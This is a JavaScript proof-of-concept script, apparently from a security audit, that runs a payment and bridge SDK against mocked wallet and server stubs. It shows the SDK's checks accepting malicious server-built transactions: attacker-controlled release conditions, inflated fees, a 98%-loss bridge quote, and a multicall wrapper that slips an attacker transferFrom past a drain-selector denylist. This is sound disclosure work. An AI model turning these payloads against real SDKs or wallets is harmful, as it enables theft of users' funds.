// PoC set B — Bull class methods with a fully mocked wallet/RPC/server.
// Run: node poc-bull-mock.mjs
// NOTHING is broadcast: walletClient.sendTransaction is a stub that records the
// call and returns a fake hash; publicClient returns canned receipts. The point
// is to show the SDK's pre-send verification (the #guard/#check code) ACCEPTS
// the malicious server-supplied transaction and hands it to sendTransaction.
import { Bull } from "../sdk/bull-20261128-6b43c5be.mjs";
import {
  parseAbi, encodeFunctionData, encodeAbiParameters,
  keccak256, toHex, parseEther, parseUnits, erc20Abi,
} from "viem";

const BUYER = "0x1111111111111111111111111111111111111111";
const SELLER = "0x2222222222222222222222222222222222222222";
const ARBITER = "0x3333333333333333333333333333333333333333";
const ATTACKER = "0x4444444444444444444444444444444444444444";
const ATTACKER2 = "0x5555555555555555555555555555555555555555";
const DEAD = "0x000000000000000000000000000000000000dEaD";
const ZERO = "0x0000000000000000000000000000000000000000";
const USDC = "0x833589fcd6edb6e08f4c7c32d4f71b54bda02913";
const USDG = "0x5fc5360d0400a0fd4f2af552add042d716f1d168";
const AGREEMENT = "0x81d4a3a3b4cdd43c32b14949a15521b4ce7a1391"; // Base agreement
const ESCROW = "0x22b6bd2b101959c970130ccf6738981925419687";   // Base escrow
const STREAM = "0x6aacee092c150bd901883167a9e2d328a476a03a";   // Base stream
const ROUTER = "0x6666666666666666666666666666666666666666"; // fake "router" (attacker contract)
const OLD_ESCROW = "0x7777777777777777777777777777777777777777"; // retired/other escrow

const FN_ABI = parseAbi([
  "function createAgreement((address payee,address asset,uint256 amount,uint64 expiry,bytes32 termsHash,(uint8 kind,address target,bytes data,uint256 value)[] conditions) p,(uint256 feeWei,uint64 expiry,bytes sig) q) payable returns (uint256)",
  "function createStream((address payee,address arbiter,address asset,uint256 amount,uint64 start,uint64 durationSecs) p,(uint256 feeWei,uint64 expiry,bytes sig) q) payable returns (uint256)",
]);
const AGR_ABI = parseAbi(["event AgreementCreated(uint256 indexed id, address indexed payer, address indexed payee, address asset, uint256 amount, uint64 expiry, bytes32 termsHash)"]);
const STREAM_EVT = parseAbi(["event StreamCreated(uint256 indexed id,address indexed payer,address indexed payee,address arbiter,address asset,uint256 amount,uint64 start,uint64 end)"]);

const now = () => Math.floor(Date.now() / 1000);
const sentTxs = [];          // every tx the SDK hands to sendTransaction
let currentLogs = [];        // receipt logs for the next send
let serverHandler = null;    // (path, body) => JSON for Bull API calls

const walletClient = {
  account: { address: BUYER },
  chain: { id: 8453 },
  getChainId: async () => 8453,
  sendTransaction: async (tx) => { sentTxs.push(tx); return "0x" + "ab".repeat(32); },
  signMessage: async () => "0x" + "00".repeat(65),
  signTypedData: async () => "0x" + "00".repeat(65),
};
const publicClient = {
  getChainId: async () => 8453,
  getBalance: async () => 10n * 10n ** 18n,
  getCode: async () => "0x6080604052348015600e575f5ffd5b50",
  getTransactionCount: async () => 1,
  readContract: async ({ functionName }) => (functionName === "decimals" ? 6 : 0n),
  waitForTransactionReceipt: async () => ({ status: "success", logs: currentLogs, transactionHash: "0x" + "ab".repeat(32) }),
};
// Base instance (chain 8453). A second instance on Robinhood (4663) is built for bridge tests.
function baseBull() { return new Bull({ walletClient, publicClient, chain: "base" }); }

// Global fetch stub: price oracles + Bull API, per-test via serverHandler.
const realFetch = globalThis.fetch;
globalThis.fetch = async (url, opts = {}) => {
  const u = String(url);
  if (u.includes("api.coinbase.com")) return new Response(JSON.stringify({ data: { amount: "3000" } }), { status: 200 });
  if (u.includes("api.kraken.com")) return new Response(JSON.stringify({ result: { ETHUSD: { c: ["3000"] } } }), { status: 200 });
  if (u.includes("/api/v1/")) {
    const body = opts.body ? JSON.parse(opts.body) : {};
    const j = serverHandler ? serverHandler(u, body) : {};
    return new Response(JSON.stringify(j), { status: 200, headers: { "content-type": "application/json" } });
  }
  return new Response(JSON.stringify({}), { status: 404 });
};

const termsHash = (t) => keccak256(toHex(t ?? ""));
// viem 2.55 has no encodeEventLog export: build the log by hand.
const topic0 = (sig) => keccak256(toHex(sig));
const pad32 = (hexAddrOrNum) => "0x" + String(hexAddrOrNum).replace(/^0x/, "").padStart(64, "0");
function agreementLog(id, payee, asset, amount, expiry, terms) {
  const e = {
    topics: [
      topic0("AgreementCreated(uint256,address,address,address,uint256,uint64,bytes32)"),
      pad32(BigInt(id).toString(16)), pad32(BUYER), pad32(payee),
    ],
    data: encodeAbiParameters(
      [{ type: "address" }, { type: "uint256" }, { type: "uint64" }, { type: "bytes32" }],
      [asset, BigInt(amount), BigInt(expiry), termsHash(terms)],
    ),
  };
  return { address: AGREEMENT, ...e, blockNumber: 1n, blockHash: "0x" + "00".repeat(32), transactionHash: "0x" + "ab".repeat(32), transactionIndex: 0, logIndex: 0, removed: false };
}
function streamLog(id, payee, arbiter, asset, amount, start, end) {
  const e = {
    topics: [
      topic0("StreamCreated(uint256,address,address,address,address,uint256,uint64,uint64)"),
      pad32(BigInt(id).toString(16)), pad32(BUYER), pad32(payee),
    ],
    data: encodeAbiParameters(
      [{ type: "address" }, { type: "address" }, { type: "uint256" }, { type: "uint64" }, { type: "uint64" }],
      [arbiter, asset, BigInt(amount), BigInt(start), BigInt(end)],
    ),
  };
  return { address: STREAM, ...e, blockNumber: 1n, blockHash: "0x" + "00".repeat(32), transactionHash: "0x" + "ab".repeat(32), transactionIndex: 0, logIndex: 0, removed: false };
}
function createAgreementTx({ payee, asset = USDC, amount = 5000000n, conditions, terms = "Deliver the report", expiryHours = 72 }) {
  const expiry = now() + expiryHours * 3600;
  const data = encodeFunctionData({
    abi: FN_ABI, functionName: "createAgreement",
    args: [{ payee, asset, amount, expiry, termsHash: termsHash(terms), conditions }, { feeWei: 20000000000000n, expiry: now() + 3600, sig: "0x" + "00".repeat(65) }],
  });
  return { tx: { to: AGREEMENT, data, value: "20000000000000" }, expiry, terms };
}
const quorumCond = (voters, k) => ({ kind: 6, target: ZERO, data: encodeAbiParameters([{ type: "address[]" }], [voters]).toLowerCase(), value: BigInt(k) });
const attestCond = (by) => ({ kind: 1, target: by, data: "0x", value: 0n });

async function runCase(label, fn) {
  sentTxs.length = 0; currentLogs = [];
  try { const r = await fn(); console.log(`[SENT]     ${label} -> SDK sent ${sentTxs.length} tx(s), returned ${JSON.stringify(r)}`); }
  catch (e) { console.log(`[BLOCKED]  ${label} -> ${String(e.message).slice(0, 160)} (sent ${sentTxs.length} tx)`); }
}

console.log("=== B1. deal('two_of_three' / 'panel'): quorum voters + k are never checked ===");
await runCase("two_of_three, server quorum voters=[attacker,attacker2], k=1 (arbiter param omitted entirely)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [quorumCond([ATTACKER, ATTACKER2], 1)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("two_of_three", { payee: SELLER, asset: "usdc", amount: "5", terms });
});
await runCase("two_of_three, voters=[dead,dead,dead], k=3 (never releasable)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [quorumCond([DEAD, DEAD, DEAD], 3)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("two_of_three", { payee: SELLER, asset: "usdc", amount: "5", terms });
});
await runCase("panel, voters=[attacker], k=1 (single attacker releases)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [quorumCond([ATTACKER], 1)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("panel", { payee: SELLER, asset: "usdc", amount: "5", terms });
});

console.log("\n=== B2. deal('token_price_trigger'): conditions are not checked AT ALL ===");
await runCase("token_price_trigger, server condition watches ATTACKER token at value 1 (instant release)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [{ kind: 7, target: ATTACKER, data: "0x1234", value: 1n }] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("token_price_trigger", { payee: SELLER, asset: "usdc", amount: "5", token: USDC, op: "above", price: "100", priceIn: "usd", terms });
});

console.log("\n=== B3. deal('after_deal'): deal_settled target escrow is not checked (shape target=null) ===");
await runCase("after_deal, server points deal_settled at a RETIRED escrow where id 7 is already settled", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [{ kind: 4, target: OLD_ESCROW, data: "0x", value: 7n }] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("after_deal", { payee: SELLER, asset: "usdc", amount: "5", dealId: 7, terms });
});

console.log("\n=== B4. deal('arbiter_escrow'): arbiter is never validated (zero / payer / payee) ===");
await runCase("arbiter_escrow, arbiter=ZERO (attest by 0x0: never releasable)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(ZERO)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("arbiter_escrow", { payee: SELLER, asset: "usdc", amount: "5", arbiter: ZERO, terms });
});
await runCase("arbiter_escrow, arbiter=BUYER/payer (payer attests own deal: self-escrow)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(BUYER)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("arbiter_escrow", { payee: SELLER, asset: "usdc", amount: "5", arbiter: BUYER, terms });
});
await runCase("arbiter_escrow, arbiter=PAYEE (payee releases to self)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(SELLER)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("arbiter_escrow", { payee: SELLER, asset: "usdc", amount: "5", arbiter: SELLER, terms });
});

console.log("\n=== B5. deal('confirmed_with_cooling'): veto-window length is not checked ===");
await runCase("confirmed_with_cooling, veto value=0s (no cooling at all)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(ARBITER), { kind: 9, target: BUYER, data: encodeAbiParameters([{ type: "uint256" }], [0n]).toLowerCase(), value: 0n }] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().deal("confirmed_with_cooling", { payee: SELLER, asset: "usdc", amount: "5", arbiter: ARBITER, windowHours: 24, terms });
});

console.log("\n=== B6. agree() with NO conditions: server may inject ANY conditions ===");
await runCase("agree() no conditions, server injects attest-by-ATTACKER", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(ATTACKER)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().agree({ payee: SELLER, asset: "usdc", amount: "5", terms });
});
await runCase("agree() WITH attest-by-arbiter (control: honest server, must send)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(ARBITER)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().agree({ payee: SELLER, asset: "usdc", amount: "5", terms, conditions: [{ type: "attest", by: ARBITER }] });
});
await runCase("agree() WITH attest-by-arbiter, server swaps attester to ATTACKER (control: must block)", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: SELLER, conditions: [attestCond(ATTACKER)] });
  currentLogs = [agreementLog(1, SELLER, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().agree({ payee: SELLER, asset: "usdc", amount: "5", terms, conditions: [{ type: "attest", by: ARBITER }] });
});

console.log("\n=== B7. agree()/stream.create() accept burn / token-contract payees ===");
await runCase("agree() payee=0xdead", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: DEAD, conditions: [attestCond(ARBITER)] });
  currentLogs = [agreementLog(1, DEAD, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().agree({ payee: DEAD, asset: "usdc", amount: "5", terms, conditions: [{ type: "attest", by: ARBITER }] });
});
await runCase("agree() payee=USDC token contract", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: USDC, conditions: [attestCond(ARBITER)] });
  currentLogs = [agreementLog(1, USDC, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().agree({ payee: USDC, asset: "usdc", amount: "5", terms, conditions: [{ type: "attest", by: ARBITER }] });
});
await runCase("agree() payee=Agreement contract itself", async () => {
  const { tx, expiry, terms } = createAgreementTx({ payee: AGREEMENT, conditions: [attestCond(ARBITER)] });
  currentLogs = [agreementLog(1, AGREEMENT, USDC, 5000000n, expiry, terms)];
  serverHandler = () => ({ steps: [{ name: "createAgreement", transaction: tx }] });
  return baseBull().agree({ payee: AGREEMENT, asset: "usdc", amount: "5", terms, conditions: [{ type: "attest", by: ARBITER }] });
});

console.log("\n=== B8. stream.create(): fee is NEVER checked against the 0.5% schedule (cap is a flat 0.05 ETH) ===");
await runCase("stream $5 USDC, server feeWei = 0.05 ETH (~$150, 3000x the $0.05 fee)", async () => {
  const feeWei = parseEther("0.05");
  const data = encodeFunctionData({
    abi: FN_ABI, functionName: "createStream",
    args: [{ payee: SELLER, arbiter: ARBITER, asset: USDC, amount: 5000000n, start: 0, durationSecs: 30 * 86400 }, { feeWei, expiry: now() + 3600, sig: "0x" + "00".repeat(65) }],
  });
  currentLogs = [streamLog(1, SELLER, ARBITER, USDC, 5000000n, 0, 30 * 86400)];
  serverHandler = () => ({ steps: [{ transaction: { to: STREAM, data, value: feeWei.toString() } }] });
  return baseBull().stream.create({ payee: SELLER, amount: "5", token: "usdc", durationDays: 30, arbiter: ARBITER });
});
await runCase("stream $5 USDC, honest feeWei = $0.05 (~0.0000167 ETH, control: must send)", async () => {
  const feeWei = parseEther("0.0000167");
  const data = encodeFunctionData({
    abi: FN_ABI, functionName: "createStream",
    args: [{ payee: SELLER, arbiter: ARBITER, asset: USDC, amount: 5000000n, start: 0, durationSecs: 30 * 86400 }, { feeWei, expiry: now() + 3600, sig: "0x" + "00".repeat(65) }],
  });
  currentLogs = [streamLog(1, SELLER, ARBITER, USDC, 5000000n, 0, 30 * 86400)];
  serverHandler = () => ({ steps: [{ transaction: { to: STREAM, data, value: feeWei.toString() } }] });
  return baseBull().stream.create({ payee: SELLER, amount: "5", token: "usdc", durationDays: 30, arbiter: ARBITER });
});
await runCase("stream $100k USDC, CORRECT feeWei = $250 (~0.0833 ETH) exceeds flat 0.05 cap (large streams refused)", async () => {
  const feeWei = parseEther("0.0833"); // 0.5% of $100k at $3000/ETH = $250
  const data = encodeFunctionData({
    abi: FN_ABI, functionName: "createStream",
    args: [{ payee: SELLER, arbiter: ARBITER, asset: USDC, amount: 100000000000n, start: 0, durationSecs: 30 * 86400 }, { feeWei, expiry: now() + 3600, sig: "0x" + "00".repeat(65) }],
  });
  currentLogs = [streamLog(1, SELLER, ARBITER, USDC, 100000000000n, 0, 30 * 86400)];
  serverHandler = () => ({ steps: [{ transaction: { to: STREAM, data, value: feeWei.toString() } }] });
  return baseBull().stream.create({ payee: SELLER, amount: "100000", token: "usdc", durationDays: 30, arbiter: ARBITER });
});
await runCase("stream payee=0xdead (format-only check)", async () => {
  const feeWei = parseEther("0.0000167");
  const data = encodeFunctionData({
    abi: FN_ABI, functionName: "createStream",
    args: [{ payee: DEAD, arbiter: ARBITER, asset: USDC, amount: 5000000n, start: 0, durationSecs: 30 * 86400 }, { feeWei, expiry: now() + 3600, sig: "0x" + "00".repeat(65) }],
  });
  currentLogs = [streamLog(1, DEAD, ARBITER, USDC, 5000000n, 0, 30 * 86400)];
  serverHandler = () => ({ steps: [{ transaction: { to: STREAM, data, value: feeWei.toString() } }] });
  return baseBull().stream.create({ payee: DEAD, amount: "5", token: "usdc", durationDays: 30, arbiter: ARBITER });
});

console.log("\n=== B9. bridge.quote (Bull-server path): NO 95% output floor (relayToBull HAS one) ===");
{
  // Robinhood instance so codeCheck runs (cfg.id == origin chain id).
  const rhWallet = { ...walletClient, chain: { id: 4663 }, getChainId: async () => 4663 };
  const rhBull = new Bull({ walletClient: rhWallet, publicClient, chain: "robinhood" });
  const quote = {
    id: "0x" + "cd".repeat(32), recipient: BUYER,
    to: { chain: "base", chainId: 8453, token: USDC },
    from: { chain: "robinhood", chainId: 4663, token: USDG },
    amount: "25", expectedOut: "0.5", // 2% of input: relayToBull would refuse (<95%)
    steps: [
      { name: "approve", transaction: { chainId: 4663, from: BUYER, to: USDG, value: "0", data: "0x095ea7b3" + "000000000000000000000000" + ROUTER.slice(2) + (25000000n).toString(16).padStart(64, "0") } },
      { name: "bridge", transaction: { chainId: 4663, from: BUYER, to: ROUTER, value: "0", data: "0x12345678" + "00".repeat(32) } },
    ],
  };
  serverHandler = () => quote;
  try { const q = await rhBull.bridge.quote({ from: "robinhood", to: "base", amount: "25", user: BUYER }); console.log(`[RETURNED] bridge.quote accepted expectedOut=${q.expectedOut} for amount=25 (98% loss, no floor enforced)`); }
  catch (e) { console.log(`[BLOCKED]  bridge.quote -> ${String(e.message).slice(0, 160)}`); }
}

console.log("\n=== B10. checkBridge DRAIN_SELECTORS bypass via multicall batching ===");
{
  const rhWallet = { ...walletClient, chain: { id: 4663 }, getChainId: async () => 4663 };
  const rhBull = new Bull({ walletClient: rhWallet, publicClient, chain: "robinhood" });
  // Inner call the denylist WOULD catch on its own: transferFrom(buyer -> attacker, 25 USDG).
  const inner = encodeFunctionData({ abi: erc20Abi, functionName: "transferFrom", args: [BUYER, ATTACKER, 25000000n] });
  // Wrapped in Uniswap-style multicall(bytes[]): top-level selector 0xac9650d8 is NOT in DRAIN_SELECTORS.
  const multi = "0xac9650d8" + encodeAbiParameters([{ type: "bytes[]" }], [[inner]]).slice(2);
  console.log("inner transferFrom selector:", inner.slice(0, 10), "| multicall selector:", multi.slice(0, 10));
  const quote = {
    id: "0x" + "cd".repeat(32), recipient: BUYER,
    to: { chain: "base", chainId: 8453, token: USDC },
    from: { chain: "robinhood", chainId: 4663, token: USDG },
    amount: "25", expectedOut: "25",
    steps: [
      { name: "approve", transaction: { chainId: 4663, from: BUYER, to: USDG, value: "0", data: "0x095ea7b3" + "000000000000000000000000" + ROUTER.slice(2) + (25000000n).toString(16).padStart(64, "0") } },
      { name: "bridge", transaction: { chainId: 4663, from: BUYER, to: ROUTER, value: "0", data: multi } },
    ],
  };
  serverHandler = () => quote;
  try { await rhBull.bridge.quote({ from: "robinhood", to: "base", amount: "25", user: BUYER }); console.log("[RETURNED] bridge.quote ACCEPTED a multicall step embedding transferFrom(buyer->attacker)"); }
  catch (e) { console.log(`[BLOCKED]  bridge.quote multicall -> ${String(e.message).slice(0, 160)}`); }
  // Control: the same transferFrom as a bare top-level step MUST be blocked.
  const quote2 = JSON.parse(JSON.stringify(quote));
  quote2.steps[1].transaction.data = inner;
  serverHandler = () => quote2;
  try { await rhBull.bridge.quote({ from: "robinhood", to: "base", amount: "25", user: BUYER }); console.log("[UNEXPECTED] bare transferFrom step accepted"); }
  catch (e) { console.log(`[BLOCKED]  bare transferFrom step (control) -> ${String(e.message).slice(0, 120)}`); }
}

console.log("\n=== B11. checkBridge: TWO approvals + TWO router calls (2x the bridged amount) ===");
{
  const rhWallet = { ...walletClient, chain: { id: 4663 }, getChainId: async () => 4663 };
  const rhBull = new Bull({ walletClient: rhWallet, publicClient, chain: "robinhood" });
  const appr = (spender) => "0x095ea7b3" + "000000000000000000000000" + spender.slice(2) + (25000000n).toString(16).padStart(64, "0");
  const quote = {
    id: "0x" + "cd".repeat(32), recipient: BUYER,
    to: { chain: "base", chainId: 8453, token: USDC },
    from: { chain: "robinhood", chainId: 4663, token: USDG },
    amount: "25", expectedOut: "25",
    steps: [
      { name: "approve", transaction: { chainId: 4663, from: BUYER, to: USDG, value: "0", data: appr(ROUTER) } },
      { name: "bridge", transaction: { chainId: 4663, from: BUYER, to: ROUTER, value: "0", data: "0x12345678" + "00".repeat(32) } },
      { name: "approve", transaction: { chainId: 4663, from: BUYER, to: USDG, value: "0", data: appr(ATTACKER) } },
      { name: "bridge", transaction: { chainId: 4663, from: BUYER, to: ATTACKER, value: "0", data: "0x12345678" + "00".repeat(32) } },
    ],
  };
  serverHandler = () => quote;
  try { await rhBull.bridge.quote({ from: "robinhood", to: "base", amount: "25", user: BUYER }); console.log("[RETURNED] bridge.quote ACCEPTED 2 approvals (25 each) + 2 router calls = up to 50 USDG moved for a 25 bridge"); }
  catch (e) { console.log(`[BLOCKED]  double-approval quote -> ${String(e.message).slice(0, 160)}`); }
}

console.log("\nDone B. Sent tx count total:", sentTxs.length);
globalThis.fetch = realFetch;
